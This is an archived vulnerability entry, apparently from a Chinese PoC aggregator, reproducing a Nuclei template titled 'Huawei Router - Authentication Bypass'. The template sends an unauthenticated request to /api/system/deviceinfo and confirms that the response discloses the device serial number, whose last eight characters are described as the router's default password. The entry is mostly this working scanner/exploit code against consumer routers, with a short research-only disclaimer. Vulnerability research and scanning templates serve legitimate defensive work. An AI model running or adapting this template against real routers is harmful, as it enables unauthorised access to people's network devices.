---
title: 'huawei-router-auth-bypass: Huawei Router - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: 华为
product: Huawei Router
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/huawei-router-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/-1dTh1o6zHl0zXSLDCwG-qu9xfnCXzoigd2926mN6trsG2tiZsiYystjnQZkbayqYkvfX74VhI8Znger_NUnqTSzQLYkEV-xzYNKCok
references:
- https://www.exploit-db.com/exploits/48310
- https://www.exploit-db.com/exploits/19185
- https://www.evilsocket.net/2015/02/01/Huawei-Modems-Authentication-Bypass/
- https://github.com/ping-0day/templates/blob/main/huawei-dg8045-auth-bypass.yaml
- https://hacked0x90.wordpress.com/2017/11/30/hg8245h-authentication-bypass/
- https://www.nmmapper.com/st/exploitdetails/48310/42571/huawei-hg630-2-router-authentication-bypass/
- https://github.com/SleepingBag945/dddd/releases
- https://support.huawei.com/enterprise/en/doc/EDOC1100202656/67e0808c/authentication-bypass-configuration
---

# huawei-router-auth-bypass: Huawei Router - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-1dTh1o6zHl0zXSLDCwG-qu9xfnCXzoigd2926mN6trsG2tiZsiYystjnQZkbayqYkvfX74VhI8Znger_NUnqTSzQLYkEV-xzYNKCok) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Huawei Router
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Huawei Routers are vulnerable to authentication bypass because the default password of this router is the last 8 characters of the device's serial number which exist on the back of the device.

## PoC

```yaml
id: huawei-router-auth-bypass

info:
  name: Huawei Router - Authentication Bypass
  author: gy741
  severity: critical
  description: Huawei Routers are vulnerable to authentication bypass because the default password of this router is the last 8 characters of the device's serial number which exist on the back of the device.
  reference:
    - https://www.exploit-db.com/exploits/48310
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-288
  metadata:
    max-request: 1
  tags: auth-bypass,router,edb,huawei,vuln

http:
  - raw:
      - |
        GET /api/system/deviceinfo HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json, text/javascript, */*; q=0.01
        Referer: {{BaseURL}}

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "DeviceName"
          - "SerialNumber"
          - "HardwareVersion"
        condition: and
# digest: 4a0a004730450220608c53c5c239a986be9f5e310baf9b598405b094bd75cac47bd2a38934a268ca022100fb46e253b836c1ba25d0985589b52e046a86c73d2aa93957c39c315137182bdc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_huawei-router-auth-bypass-huawei-router-authentication-bypass.yaml`](../../pocs/2025/2025_huawei-router-auth-bypass-huawei-router-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/huawei-router-auth-bypass.yaml
- https://www.exploit-db.com/exploits/48310
- https://www.exploit-db.com/exploits/19185
- https://www.evilsocket.net/2015/02/01/Huawei-Modems-Authentication-Bypass/
- https://github.com/ping-0day/templates/blob/main/huawei-dg8045-auth-bypass.yaml
- https://hacked0x90.wordpress.com/2017/11/30/hg8245h-authentication-bypass/
- https://www.nmmapper.com/st/exploitdetails/48310/42571/huawei-hg630-2-router-authentication-bypass/
- https://github.com/SleepingBag945/dddd/releases
- https://support.huawei.com/enterprise/en/doc/EDOC1100202656/67e0808c/authentication-bypass-configuration
